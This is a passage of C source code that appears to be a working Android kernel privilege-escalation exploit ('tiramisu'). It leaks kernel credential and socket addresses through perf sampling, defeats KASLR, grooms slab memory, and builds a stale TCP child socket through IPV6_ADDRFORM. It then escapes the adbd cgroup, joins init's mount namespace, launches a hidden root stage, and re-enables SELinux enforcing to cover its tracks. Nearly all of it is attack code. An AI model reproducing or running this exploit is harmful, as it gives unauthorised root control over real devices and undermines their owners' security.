 self[sizeof(self) - 1] = '\0';
 for (i = 0; paths[i] != NULL; i++) {
  if (cgroup_write_pid(paths[i], getpid()) == 0) {
   moved++;
   logmsg("[*] cgroup move -> %s\n", paths[i]);
  }
 }
 if (moved == 0) {
  (void)mount(NULL, "/sys/fs/cgroup", NULL, MS_REMOUNT, NULL);
  for (i = 0; paths[i] != NULL; i++) {
   if (cgroup_write_pid(paths[i], getpid()) == 0) {
    moved++;
    logmsg("[*] cgroup move (after remount) -> %s\n",
         paths[i]);
   }
  }
 }
 if (moved == 0)
  logmsg("[!] cgroup escape failed (self=%s)\n", self);
 else
  logmsg("[*] escaped adbd cgroup (self=%s, %d moves)\n", self, moved);
}
static void enter_init_mount_ns(void)
{
 char self[128] = "?", init[128] = "?";
 int fd = open("/proc/1/ns/mnt", O_RDONLY | O_CLOEXEC);
 if (readlink("/proc/self/ns/mnt", self, sizeof(self) - 1) < 0)
  self[0] = '?';
 if (readlink("/proc/1/ns/mnt", init, sizeof(init) - 1) < 0)
  init[0] = '?';
 if (fd < 0) {
  logmsg("[!] init mnt ns open failed: %s\n", strerror(errno));
  return;
 }
 if (setns(fd, CLONE_NEWNS) == 0) {
  logmsg("[*] joined init mount ns (%s -> %s)\n", self, init);
 } else {
  logmsg("[!] setns init mnt failed: %s (self=%s init=%s)\n",
       strerror(errno), self, init);
 }
 close(fd);
}
static _Noreturn void helper_run_service(void)
{
 static const char stage[] = "/data/local/tmp/.tiramisu/tiramisu-root";
 pid_t p;
 escape_adbd_cgroup();
 enter_init_mount_ns();
 (void)setenv("PATH",
       "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:/system_ext/bin:/system/bin:/system/xbin:/odm/bin:/vendor/bin:/vendor/xbin",
       1);
 (void)setenv("TIRAMISU_STAGE_DIR", "/data/local/tmp/.tiramisu", 1);
 (void)setenv("TIRAMISU_KMI", "android12-5.10", 1);
 p = fork();
 if (p == 0) {
  close(3);
  close(4);
  execv(stage, (char *const[]){ (char *)stage, NULL });
  logmsg("[-] stage exec %s: %s\n", stage,
       strerror(errno));
  _exit(126);
 }
 for (;;) {
  siginfo_t si;
  memset(&si, 0, sizeof(si));
  if (waitid(P_PID, p, &si, WEXITED | WNOHANG | WNOWAIT) == 0 &&
      si.si_pid == p)
   break;
  if (access("/system/bin/su", X_OK) == 0)
   break;
  usleep(500000);
 }
 logmsg("[+] tiramisu stage complete; parking\n");
 {


  int fd = open("/dev/.root_success",
         O_WRONLY | O_CREAT | O_CLOEXEC | O_TRUNC, 0644);
  if (fd >= 0) {
   static const char m[] = "tiramisu root active\n";
   ssize_t wr = write(fd, m, sizeof(m) - 1);
   (void)wr;
   close(fd);
   logmsg("[+] root marker written to /dev/.root_success\n");
  } else {
   logmsg("[!] root marker: %s\n", strerror(errno));
  }
 }
 {
  int fd = open(SELINUX_ENFORCE_PATH, O_WRONLY | O_CLOEXEC);
  if (fd >= 0) {
   ssize_t wr = write(fd, "1", 1);
   if (wr == 1)
    logmsg("[+] selinux enforcing restored\n");
   else
    logmsg("[!] selinux enforce write: %s\n",
         strerror(errno));
   close(fd);
  } else {
   logmsg("[!] selinux enforce open: %s\n",
        strerror(errno));
  }
 }
 for (;;)
  pause();
}
static _Noreturn void cred_child_main(void)
{
 struct cred_report rep;
 char ch;
 int hello = CHILD_HELLO;
 pin_cpu(STAGE_CPU);
 (void)signal(SIGPIPE, SIG_IGN);
 if (write(4, &hello, sizeof(hello)) != sizeof(hello))
  _exit(130);
 if (read(3, &ch, 1) != 1)
  _exit(131);
 {
  uint64_t self_cred = 0;
  if (leak_cred_two_pass(&self_cred) != 0)
   self_cred = 0;
  if (write(4, &hello, sizeof(hello)) != sizeof(hello))
   _exit(132);
  if (write(4, &self_cred, sizeof(self_cred)) !=
      (ssize_t)sizeof(self_cred))
   _exit(137);
 }
 for (;;) {
  if (read(3, &ch, 1) != 1)
   _exit(133);
  if (ch == 'R')
   helper_run_service();
  memset(&rep, 0, sizeof(rep));
  rep.magic = CHILD_MAGIC;
  if (ch == 'Z') {
   int ret = 0, err = 0;
   rep.uid = (int32_t)syscall(SYS_getuid);
   rep.euid = (int32_t)syscall(SYS_geteuid);
   rep.self_cred = leak_cred_after_setuid(0, &ret,
              &err);
   rep.setuid_ret = (int32_t)ret;
   rep.setuid_errno = (int32_t)err;
  } else {
   rep.uid = (int32_t)syscall(SYS_getuid);
   rep.euid = (int32_t)syscall(SYS_geteuid);
   rep.setuid_ret = 0;
   rep.setuid_errno = 0;
  }
  {
   uid_t ru = 0, eu = 0, su = 0;
   uint32_t proc_uid = 0xffffffffU;
   getresuid(&ru, &eu, &su);
   rep.ruid = (int32_t)ru;
   rep.reuid = (int32_t)eu;
   rep.rsuid = (int32_t)su;
   rep.proc_uid_ok = read_proc_uid(getpid(), &proc_uid)
        ? 1 : 0;
   rep.proc_uid = proc_uid;
   rep.enforce = (int32_t)read_selinux_enforce();
   rep.caps_ok = read_proc_caps(&rep.cap_inh,
           &rep.cap_prm,
           &rep.cap_eff,
           &rep.cap_bnd,
           &rep.cap_amb) ? 1 : 0;
  }
  if (write(4, &rep, sizeof(rep)) != sizeof(rep))
   _exit(135);
  logmsg("[helper] %c uid=%d euid=%d setuid(0)=%d/%d "
       "resuid=%d/%d/%d caps=%#llx/%#llx/%#llx/%#llx/%#llx\n",
       ch, rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
       rep.ruid, rep.reuid, rep.rsuid,
       (unsigned long long)rep.cap_inh,
       (unsigned long long)rep.cap_prm,
       (unsigned long long)rep.cap_eff,
       (unsigned long long)rep.cap_bnd,
       (unsigned long long)rep.cap_amb);
 }
}
static uint64_t leak_cred(void)
{
 int attempt;
 for (attempt = 0; attempt < 4; attempt++) {
  int go[2], st[2];
  pid_t p;
  int hello = 0;
  bool ok;
  if (pipe(go) != 0 || pipe(st) != 0)
   return 0;
  p = fork();
  if (p == 0) {
   int g2, s2;
   char ch;
   close(go[1]);
   close(st[0]);
   g2 = fcntl(go[0], F_DUPFD, 20);
   s2 = fcntl(st[1], F_DUPFD, 20);
   if (g2 < 0 || s2 < 0)
    _exit(125);
   close(go[0]);
   close(st[1]);
   dup2(g2, 3);
   close(g2);
   dup2(s2, 4);
   close(s2);
   pin_cpu(STAGE_CPU);
   if (read(3, &ch, 1) != 1)
    _exit(126);
   {
    extern char **environ;
    char *const av[] = { (char *)"/proc/self/exe",
           (char *)CHILD_TAG, NULL };
    execve("/proc/self/exe", av, environ);
   }
   _exit(127);
  }
  if (p < 0) {
   close(go[0]);
   close(go[1]);
   close(st[0]);
   close(st[1]);
   return 0;
  }
  close(go[0]);
  close(st[1]);
  if (write(go[1], "A", 1) != 1)
   logmsg("[!] go write failed\n");
  {
   struct pollfd pf = { .fd = st[0], .events = POLLIN };
   ok = poll(&pf, 1, 8000) > 0 &&
        read(st[0], &hello, sizeof(hello)) ==
         (ssize_t)sizeof(hello) &&
        hello == CHILD_HELLO;
  }
  if (!ok) {
   logmsg("[-] cred helper did not start (attempt %d)\n",
        attempt);
   close(go[1]);
   close(st[0]);
   kill(p, SIGKILL);
   waitpid(p, NULL, 0);
   continue;
  }
  {
   uint64_t cred = 0, regcred = 0;
   struct perf_ring ring;
   bool tp = false;
   if (g_kmem_alloc_id != 0 &&
       perf_ring_open(&ring, g_kmem_alloc_id,
        (pid_t)p) == 0) {
    perf_set_filter(&ring, "bytes_req == 168");
    (void)ioctl(ring.fd, PERF_EVENT_IOC_RESET, 0);
    perf_enable(&ring, 1);
    tp = true;
   }
   if (write(go[1], "B", 1) != 1)
    logmsg("[!] go2 write failed\n");
   {
    struct pollfd pf = { .fd = st[0], .events = POLLIN };
    ok = poll(&pf, 1, 30000) > 0 &&
         read(st[0], &hello, sizeof(hello)) ==
          (ssize_t)sizeof(hello) &&
         hello == CHILD_HELLO;
   }
   if (tp)
    perf_enable(&ring, 0);
   if (!ok) {
    if (tp)
     perf_ring_close(&ring);
    logmsg("[-] cred helper phase 2 failed (attempt %d)\n",
         attempt);
    close(go[1]);
    close(st[0]);
    kill(p, SIGKILL);
    waitpid(p, NULL, 0);
    continue;
   }
   if (read(st[0], &regcred, sizeof(regcred)) !=
       (ssize_t)sizeof(regcred))
    regcred = 0;
   if (tp) {
    struct kmem_ev *evs =
     malloc(sizeof(*evs) * 4096);
    int c = evs ? perf_collect(&ring,
          g_kmem_alloc_id,
          evs, 4096) : 0;
    int i, matches = 0;
    uint64_t site = 0;
    for (i = 0; i < c; i++) {
     if (evs[i].req != CRED_REQ ||
         evs[i].alloc != CRED_ALLOC ||
         evs[i].site !=
      CRED_ALLOC_RET + g_slide ||
         !kernel_ptr(evs[i].ptr))
      continue;
     if (cred == 0) {
      cred = evs[i].ptr;
      site = evs[i].site;
     }
     matches++;
    }
    free(evs);
    perf_ring_close(&ring);
    if (matches > 1) {
     logmsg("[-] cred tracepoint ambiguous: "
          "%d allocations\n", matches);
     cred = 0;
    } else if (cred != 0) {
     bool slide_ok = set_slide_from_site(site);
     logmsg("[+] cred tracepoint: cred=%#llx "
          "site=%#llx matches=%d slide=%#llx "
          "slide_ok=%d\n",
          (unsigned long long)cred,
          (unsigned long long)site, matches,
          (unsigned long long)g_slide,
          slide_ok ? 1 : 0);
    }
   }
   if (cred == 0 && regcred != 0) {
    cred = regcred;
    logmsg("[+] helper cred=%#llx from register leak\n",
         (unsigned long long)cred);
   }
   if (cred != 0) {
    g_helper_pid = p;
    g_helper_go = go[1];
    g_helper_st = st[0];
    return cred;
   }
   logmsg("[-] no usable helper cred (attempt %d, reg=%#llx)\n",
        attempt, (unsigned long long)regcred);
  }
  close(go[1]);
  close(st[0]);
  kill(p, SIGKILL);
  waitpid(p, NULL, 0);
 }
 return 0;
}
static void helper_send(char ch)
{
 if (g_helper_go >= 0)
  if (write(g_helper_go, &ch, 1) != 1) {
  }
}
static void helper_trigger(void)
{
 helper_send('Z');
}
static bool read_proc_uid(pid_t pid, uint32_t *uid_out)
{
 char path[64], buf[4096];
 char *p;
 ssize_t got;
 int fd;
 snprintf(path, sizeof(path), "/proc/%d/status", (int)pid);
 fd = open(path, O_RDONLY | O_CLOEXEC);
 if (fd < 0)
  return false;
 got = read(fd, buf, sizeof(buf) - 1);
 close(fd);
 if (got <= 0)
  return false;
 buf[got] = '\0';
 p = strstr(buf, "\nUid:");
 if (!p)
  return false;
 p += 5;
 while (*p == '\t' || *p == ' ')
  p++;
 if (*p < '0' || *p > '9')
  return false;
 *uid_out = (uint32_t)strtoul(p, NULL, 10);
 return true;
}
static bool proc_cap_field(char *buf, const char *key, uint64_t *out)
{
 char *p = strstr(buf, key);
 char *end = NULL;
 unsigned long long value;
 if (p == NULL)
  return false;
 p += strlen(key);
 while (*p == '\t' || *p == ' ')
  p++;
 if (*p == '\0')
  return false;
 errno = 0;
 value = strtoull(p, &end, 16);
 if (end == p || errno != 0)
  return false;
 *out = (uint64_t)value;
 return true;
}
static bool read_proc_caps(uint64_t *inh, uint64_t *prm, uint64_t *eff,
      uint64_t *bnd, uint64_t *amb)
{
 char buf[4096];
 ssize_t got;
 int fd;
 *inh = *prm = *eff = *bnd = *amb = 0;
 fd = open("/proc/self/status", O_RDONLY | O_CLOEXEC);
 if (fd < 0)
  return false;
 got = read(fd, buf, sizeof(buf) - 1);
 close(fd);
 if (got <= 0)
  return false;
 buf[got] = '\0';
 return proc_cap_field(buf, "\nCapInh:", inh) &&
        proc_cap_field(buf, "\nCapPrm:", prm) &&
        proc_cap_field(buf, "\nCapEff:", eff) &&
        proc_cap_field(buf, "\nCapBnd:", bnd) &&
        proc_cap_field(buf, "\nCapAmb:", amb);
}
static bool helper_read_report(struct cred_report *rep, int timeout_ms)
{
 struct pollfd pf = { .fd = g_helper_st, .events = POLLIN };
 if (g_helper_st < 0)
  return false;
 if (poll(&pf, 1, timeout_ms) <= 0)
  return false;
 if (read(g_helper_st, rep, sizeof(*rep)) != (ssize_t)sizeof(*rep))
  return false;
 return rep->magic == CHILD_MAGIC;
}
static bool helper_status(struct cred_report *rep)
{
 unsigned int attempt;
 for (attempt = 0; attempt < 3U; attempt++) {
  helper_send('S');
  if (helper_read_report(rep, 8000))
   return true;
 }
 return false;
}
static int make_v4_listener(uint16_t *port_out)
{
 struct sockaddr_in addr;
 socklen_t len = sizeof(addr);
 int one = 1;
 int fd;
 memset(&addr, 0, sizeof(addr));
 addr.sin_family = AF_INET;
 addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
 fd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
 if (fd < 0)
  return -1;
 if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0)
  goto fail;
 if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0)
  goto fail;
 if (listen(fd, 512) != 0)
  goto fail;
 if (getsockname(fd, (struct sockaddr *)&addr, &len) != 0)
  goto fail;
 *port_out = ntohs(addr.sin_port);
 return fd;
fail:
 close(fd);
 return -1;
}
#define REGS_RING_PAGES 64U
#define REGS_ATTR_SIZE 112
#define REGS_PERIOD 2000ULL
#define REGS_MAX_VALUES 512U
#define REGS_ARM64_MAX 33U
#define REGS_HAMMER 8192U
#define REGS_IMAGE_SPAN 0x10000000ULL
struct reg_hist {
 uint64_t value;
 unsigned int count;
};
static int find_full_slab(const uint64_t *addr, int n, unsigned *order_out,
     uint64_t *base_out);
static uint64_t g_regs_mask;
static int regs_ring_open(struct perf_ring *r)
{
 struct perf_event_attr attr;
 int fd;
 memset(r, 0, sizeof(*r));
 r->fd = -1;
 memset(&attr, 0, sizeof(attr));
 attr.type = PERF_TYPE_HARDWARE;
 attr.size = REGS_ATTR_SIZE;
 attr.config = PERF_COUNT_HW_CPU_CYCLES;
 attr.sample_period = REGS_PERIOD;
 attr.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
 attr.sample_regs_intr = (1ULL << REGS_ARM64_MAX) - 1ULL;
 attr.disabled = 1;
 attr.exclude_kernel = 1;
 attr.exclude_hv = 1;
 attr.wakeup_events = 1;
 fd = perf_open_event(&attr, 0);
 if (fd < 0 && errno == EINVAL) {
  attr.sample_regs_intr = (1ULL << 30) - 1ULL;
  fd = perf_open_event(&attr, 0);
 }
 if (fd < 0)
  return -1;
 g_regs_mask = attr.sample_regs_intr;
 r->fd = fd;
 r->map_sz = PAGE_SZ * (REGS_RING_PAGES + 1U);
 r->base = mmap(NULL, r->map_sz, PROT_READ | PROT_WRITE, MAP_SHARED,
         fd, 0);
 if (r->base == MAP_FAILED) {
  r->base = NULL;
  close(fd);
  r->fd = -1;
  return -1;
 }
 return 0;
}
static void regs_hist_add(struct reg_hist *hist, unsigned int *nvals,
    uint64_t value)
{
 unsigned int i;
 for (i = 0; i < *nvals; i++) {
  if (hist[i].value == value) {
   hist[i].count++;
   return;
  }
 }
 if (*nvals < REGS_MAX_VALUES) {
  hist[*nvals].value = value;
  hist[*nvals].count = 1U;
  (*nvals)++;
 }
}
static bool image_address(uint64_t value)
{
 uint64_t relative;
 if (!g_slide_ok)
  return false;
 relative = value - g_slide;
 return relative + REGS_IMAGE_SPAN >= KASLR_LINK_BASE &&
        relative <= KASLR_LINK_BASE + REGS_IMAGE_SPAN;
}
static void regs_collect(struct perf_ring *r, struct reg_hist *hist,
    unsigned int *nvals)
{
 struct perf_event_mmap_page *meta = r->base;
 size_t doff = meta->data_offset ? (size_t)meta->data_offset : PAGE_SZ;
 size_t dsz = meta->data_size ? (size_t)meta->data_size :
          r->map_sz - doff;
 unsigned char *ring = (unsigned char *)r->base + doff;
 uint64_t head = meta->data_head;
 uint64_t tail = meta->data_tail;
 __sync_synchronize();
 while (tail < head) {
  struct perf_event_header header;
  unsigned char record[512];
  ring_copy(record, ring, dsz, tail, sizeof(header));
  memcpy(&header, record, sizeof(header));
  if ((size_t)header.size < sizeof(header))
   break;
  if (header.type == PERF_RECORD_SAMPLE &&
      header.size <= sizeof(record)) {
   unsigned char sample[512];
   uint64_t abi;
   uint64_t offset = 16U;
   unsigned int bit;
   ring_copy(sample, ring, dsz, tail, header.size);
   memcpy(&abi, sample + offset, sizeof(abi));
   offset += sizeof(abi);
   if (abi == PERF_SAMPLE_REGS_ABI_64) {
    for (bit = 0; bit < REGS_ARM64_MAX; bit++) {
     uint64_t value;
     if (!(g_regs_mask & (1ULL << bit)))
      continue;
     if (offset + sizeof(value) >
         header.size)
      break;
     memcpy(&value, sample + offset,
            sizeof(value));
     offset += sizeof(value);
     if (kernel_ptr(value) &&
         !image_address(value))
      regs_hist_add(hist, nvals, value);
    }
   }
  }
  tail += header.size;
  meta->data_tail = tail;
 }
}
static int regs_measure(int fd, bool cred_mode, struct reg_hist *top,
   unsigned int max, unsigned int *top_count)
{
 struct perf_ring ring;
 struct reg_hist hist[REGS_MAX_VALUES];
 unsigned int nvals = 0;
 unsigned int i;
 unsigned int hammer;
 *top_count = 0;
 if (regs_ring_open(&ring) != 0)
  return -1;
 (void)ioctl(ring.fd, PERF_EVENT_IOC_RESET, 0);
 (void)ioctl(ring.fd, PERF_EVENT_IOC_ENABLE, 0);
 for (hammer = 0; hammer < REGS_HAMMER; hammer++) {
  if (cred_mode) {
   (void)getuid();
  } else {
   struct tcp_info information;
   socklen_t size = sizeof(information);
   (void)getsockopt(fd, IPPROTO_TCP, TCP_INFO,
      &information, &size);
  }
 }
 (void)ioctl(ring.fd, PERF_EVENT_IOC_DISABLE, 0);
 regs_collect(&ring, hist, &nvals);
 perf_ring_close(&ring);
 if (nvals == 0)
  return -1;
 for (i = 0; i < max; i++) {
  unsigned int best = 0;
  unsigned int j;
  unsigned int k;
  for (j = 1; j < nvals; j++) {
   bool already = false;
   for (k = 0; k < *top_count; k++)
    if (top[k].value == hist[j].value)
     already = true;
   if (already)
    continue;
   if (hist[j].count > hist[best].count)
    best = j;
  }
  if (hist[best].count == 0)
   break;
  top[*top_count] = hist[best];
  (*top_count)++;
  hist[best].count = 0;
 }
 return 0;
}
#define REGS_TOP 32U
#define REGS_MAX_SOCKS 64U
static bool candidate_unique(unsigned int index, unsigned int made,
        struct reg_hist tops[REGS_MAX_SOCKS][REGS_TOP],
        const unsigned int *top_counts, uint64_t value)
{
 unsigned int k, m;
 for (k = 0; k < made; k++) {
  if (k == index)
   continue;
  for (m = 0; m < top_counts[k]; m++)
   if (tops[k][m].value == value)
    return false;
 }
 return true;
}
static unsigned int select_full_order3_slabs(unsigned int made,
          struct reg_hist tops[REGS_MAX_SOCKS][REGS_TOP],
          const unsigned int *top_counts,
          uint64_t *addrs)
{
 uint64_t bases[REGS_MAX_SOCKS];
 unsigned int nbases = 0, slabs = 0;
 unsigned int i, j, k, m, slot;
 for (i = 0; i < made; i++) {
  if (addrs[i] != 0)
   continue;
  for (j = 0; j < top_counts[i]; j++) {
   uint64_t v = tops[i][j].value;
   uint64_t base;
   uint64_t vals[TCPV6_MAX_OBJECTS];
   unsigned int socks[TCPV6_MAX_OBJECTS];
   bool used[REGS_MAX_SOCKS];
   bool seen = false, ok = true;
   if (!kernel_ptr(v) || image_address(v))
    continue;
   if (!candidate_unique(i, made, tops, top_counts, v))
    continue;
   base = v & ~((PAGE_SZ << 3) - 1ULL);
   for (k = 0; k < nbases; k++)
    if (bases[k] == base)
     seen = true;
   if (seen)
    continue;
   memset(used, 0, sizeof(used));
   for (slot = 0; slot < TCPV6_MAX_OBJECTS; slot++) {
    uint64_t want = base +
     (uint64_t)slot * TCPV6_STRIDE;
    int found = -1;
    for (k = 0; k < made && found < 0; k++) {
     if (used[k] || addrs[k] != 0)
      continue;
     for (m = 0; m < top_counts[k]; m++) {
      if (tops[k][m].value == want &&
          candidate_unique(k, made,
             tops,
             top_counts,
             want)) {
       found = (int)k;
       break;
      }
     }
    }
    if (found < 0) {
     ok = false;
     break;
    }
    used[found] = true;
    socks[slot] = (unsigned int)found;
    vals[slot] = want;
   }
   if (ok) {
    for (slot = 0; slot < TCPV6_MAX_OBJECTS;
         slot++)
     addrs[socks[slot]] = vals[slot];
    if (nbases < REGS_MAX_SOCKS)
     bases[nbases++] = base;
    slabs++;
    break;
   }
  }
 }
 return slabs;
}
static int create_sockets_and_leak_regs(int *fds, uint64_t *addrs, int want)
{
 static struct reg_hist tops[REGS_MAX_SOCKS][REGS_TOP];
 unsigned int top_counts[REGS_MAX_SOCKS];
 unsigned int order = 0;
 uint64_t base = 0;
 unsigned int made = 0;
 unsigned int i;
 unsigned int round;
 if (want > (int)REGS_MAX_SOCKS)
  want = (int)REGS_MAX_SOCKS;
 while (made < (unsigned int)want) {
  int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
  int zero = 0;
  if (fd < 0)
   break;
  if (setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero,
          sizeof(zero)) != 0) {
   close(fd);
   break;
  }
  fds[made++] = fd;
 }
 memset(addrs, 0, sizeof(*addrs) * made);
 memset(top_counts, 0, sizeof(top_counts));
 {
  unsigned int slabs = 0;
  for (round = 0; round < 4; round++) {
   for (i = 0; i < made; i++) {
    if (regs_measure(fds[i], false, tops[i],
       REGS_TOP, &top_counts[i]) != 0)
     top_counts[i] = 0;
   }
   slabs += select_full_order3_slabs(made, tops,
         top_counts, addrs);
   if (slabs >= 3 || slabs >= made / TCPV6_MAX_OBJECTS)
    break;
  }
 }
 for (i = 0; i < made; i++) {
  bool neighbour = false;
  unsigned int other;
  for (other = 0; other < made && !neighbour; other++) {
   uint64_t difference;
   if (other == i || addrs[other] == 0 || addrs[i] == 0)
    continue;
   difference = addrs[i] > addrs[other] ?
    addrs[i] - addrs[other] : addrs[other] - addrs[i];
   if (difference % TCPV6_STRIDE == 0)
    neighbour = true;
  }
  if (!neighbour)
   addrs[i] = 0;
 }
 logmsg("[+] register leak: %u sockets, full slab %s\n", made,
      find_full_slab(addrs, (int)made, &order, &base) >= 0 ? "found" :
      "not found");
 return (int)made;
}
static uint64_t pick_new_cred(const struct reg_hist *first,
         unsigned int first_count,
         const struct reg_hist *second,
         unsigned int second_count)
{
 uint64_t chosen = 0;
 unsigned int i, j;
 for (i = 0; i < second_count && chosen == 0; i++) {
  bool shared = false;
  if (second[i].value < 0xffffff8000000000ULL ||
      second[i].value >= 0xffffffc000000000ULL)
   continue;
  for (j = 0; j < first_count; j++)
   if (first[j].value == second[i].value)
    shared = true;
  if (!shared)
   chosen = second[i].value;
 }
 return chosen;
}
static int leak_cred_two_pass(uint64_t *out)
{
 struct reg_hist first[REGS_TOP];
 struct reg_hist second[REGS_TOP];
 unsigned int first_count = 0;
 unsigned int second_count = 0;
 uint64_t chosen = 0;
 if (regs_measure(-1, true, first, REGS_TOP, &first_count) != 0)
  return -1;
 if (setuid(getuid()) != 0)
  return -1;
 if (regs_measure(-1, true, second, REGS_TOP, &second_count) != 0)
  return -1;
 chosen = pick_new_cred(first, first_count, second, second_count);
 if (chosen == 0)
  return -1;
 *out = chosen;
 return 0;
}
static uint64_t leak_cred_after_setuid(uid_t uid, int *ret_out, int *err_out)
{
 struct reg_hist first[REGS_TOP];
 struct reg_hist second[REGS_TOP];
 unsigned int first_count = 0;
 unsigned int second_count = 0;
 bool first_ok;
 first_ok = regs_measure(-1, true, first, REGS_TOP,
    &first_count) == 0;
 errno = 0;
 *ret_out = (int)syscall(SYS_setuid, uid);
 *err_out = errno;
 if (!first_ok)
  return 0;
 if (regs_measure(-1, true, second, REGS_TOP, &second_count) != 0)
  return 0;
 return pick_new_cred(first, first_count, second, second_count);
}
static int leak_cred_regs(uint64_t *out)
{
 return leak_cred_two_pass(out);
}
static int create_sockets_and_leak(int *fds, uint64_t *addrs, int want)
{
 struct perf_ring ring;
 struct kmem_ev *evs = malloc(sizeof(*evs) * 8192);
 int i, made = 0, found = 0, collected = 0;
 if (!evs)
  return -1;
 if (perf_ring_open(&ring, g_kmem_alloc_id, getpid()) != 0) {
  logmsg("[-] perf ring for socket leak failed\n");
  free(evs);
  return -1;
 }
 perf_set_filter(&ring, "bytes_req == 2496");
 (void)ioctl(ring.fd, PERF_EVENT_IOC_RESET, 0);
 perf_enable(&ring, 1);
 for (i = 0; i < want; i++) {
  int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
  int zero = 0;
  if (fd < 0) {
   logmsg("[!] socket(AF_INET6) #%d: %s\n", i,
        strerror(errno));
   break;
  }
  if (setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero,
          sizeof(zero)) != 0) {
   logmsg("[!] IPV6_V6ONLY: %s\n", strerror(errno));
   close(fd);
   break;
  }
  fds[made++] = fd;
  if ((i & 31) == 31 && collected < 8192)
   collected += perf_collect(&ring, g_kmem_alloc_id,
        evs + collected,
        8192 - collected);
 }
 perf_enable(&ring, 0);
 if (collected < 8192)
  collected += perf_collect(&ring, g_kmem_alloc_id,
       evs + collected,
       8192 - collected);
 perf_ring_close(&ring);
 for (i = 0; i < collected && found < made; i++) {
  if (evs[i].req != TCPV6_OBJECT_SIZE ||
      evs[i].alloc != TCPV6_STRIDE)
   continue;
  addrs[found++] = evs[i].ptr;
 }
 free(evs);
 if (found != made) {
  int j;
  logmsg("[-] leaked %d/%d socket addresses\n", found, made);
  for (j = 0; j < made; j++) {
   close(fds[j]);
   fds[j] = -1;
  }
  return -1;
 }
 logmsg("[+] leaked %d TCPv6 socket addresses\n", found);
 return made;
}
static int find_full_slab(const uint64_t *addr, int n, unsigned *order_out,
     uint64_t *base_out)
{
 unsigned order;
 int fallback_first = -1;
 uint64_t fallback_base = 0;
 for (order = 3;; order--) {
  uint64_t align = PAGE_SZ << order;
  unsigned nobj = (unsigned)(align / TCPV6_STRIDE);
  int j;
  if (nobj == 0)
   nobj = 1;
  for (j = 0; j < n; j++) {
   uint64_t b = addr[j] & ~(align - 1ULL);
   unsigned i, have = 0;
   int first = -1;
   if (addr[j] == 0)
    continue;
   for (i = 0; i < nobj; i++) {
    uint64_t want = b + (uint64_t)i * TCPV6_STRIDE;
    int k, hit = -1;
    for (k = 0; k < n; k++)
     if (addr[k] == want) {
      hit = k;
      break;
     }
    if (hit >= 0) {
     have++;
     if (first < 0)
      first = hit;
    }
   }
   if (have == nobj && first >= 0) {
    if (order == 3) {
     uint64_t buddy = b ^ align;
     bool buddy_owned = false;
     int k;
     for (k = 0; k < n; k++) {
      if (addr[k] != 0 &&
          (addr[k] & ~(align - 1ULL)) ==
           buddy) {
       buddy_owned = true;
       break;
      }
     }
     if (buddy_owned) {
      *order_out = order;
      *base_out = b;
      return first;
     }
     if (fallback_first < 0) {
      fallback_first = first;
      fallback_base = b;
     }
     continue;
    }
    *order_out = order;
    *base_out = b;
    return first;
   }
  }
  if (order == 3 && fallback_first >= 0) {
   *order_out = 3;
   *base_out = fallback_base;
   return fallback_first;
  }
  if (order == 0)
   break;
 }
 return -1;
}
static int make_stale_child(int fd, uint16_t l4port)
{
 struct sockaddr_in6 mapped;
 struct sockaddr unspec;
 struct sockaddr_in local;
 struct sockaddr_in peer;
 socklen_t len;
 uint16_t port;
 int family = AF_INET;
 int one = 1;
 int p, c;
 struct linger lin = { .l_onoff = 1, .l_linger = 0 };
 memset(&mapped, 0, sizeof(mapped));
 mapped.sin6_family = AF_INET6;
 mapped.sin6_port = htons(l4port);
 mapped.sin6_addr.s6_addr32[2] = htonl(0x0000ffffU);
 mapped.sin6_addr.s6_addr32[3] = htonl(INADDR_LOOPBACK);
 if (connect(fd, (struct sockaddr *)&mapped, sizeof(mapped)) != 0) {
  logmsg("[!] mapped connect: %s\n", strerror(errno));
  return -1;
 }
 if (setsockopt(fd, IPPROTO_IPV6, IPV6_ADDRFORM, &family,
         sizeof(family)) != 0) {
  logmsg("[!] IPV6_ADDRFORM: %s\n", strerror(errno));
  return -1;
 }
 memset(&unspec, 0, sizeof(unspec));
 unspec.sa_family = AF_UNSPEC;
 if (connect(fd, &unspec, sizeof(unspec)) != 0 &&
     errno != EAFNOSUPPORT) {
  logmsg("[!] connect(AF_UNSPEC): %s\n", strerror(errno));
  return -1;
 }
 if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0) {
  logmsg("[!] SO_REUSEADDR: %s\n", strerror(errno));
  return -1;
 }
 memset(&local, 0, sizeof(local));
 local.sin_family = AF_INET;
 local.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
 if (bind(fd, (struct sockaddr *)&local, sizeof(local)) != 0) {
  logmsg("[!] bind: %s\n", strerror(errno));
  return -1;
 }
 if (listen(fd, 8) != 0) {
  logmsg("[!] listen: %s\n", strerror(errno));
  return -1;
 }
 len = sizeof(local);
 if (getsockname(fd, (struct sockaddr *)&local, &len) != 0) {
  logmsg("[!] getsockname: %s\n", strerror(errno));
  return -1;
 }
 port = ntohs(local.sin_port);
 p = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
 if (p < 0) {
  logmsg("[!] client socket: %s\n", strerror(errno));
  return -1;
 }
 memset(&peer, 0, sizeof(peer));
 peer.sin_family = AF_INET;
 peer.sin_port = htons(port);
 peer.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
 if (connect(p, (struct sockaddr *)&peer, sizeof(peer)) != 0) {
  logmsg("[!] client connect: %s\n", strerror(errno));
  close(p);
  return -1;
 }
 c = accept4(fd, NULL, NULL, SOCK_CLOEXEC);
 if (c < 0) {
  logmsg("[!] accept(stale child): %s\n", strerror(errno));
  close(p);
  return -1;
 }
 if (setsockopt(c, SOL_SOCKET, SO_LINGER, &lin, sizeof(lin)) != 0)
  logmsg("[!] SO_LINGER: %s\n", strerror(errno));
 close(p);
 return c;
}
#define FAKE_BLK_OFF 0x100U
#define FAKE_BLK_OFF2 0x200U
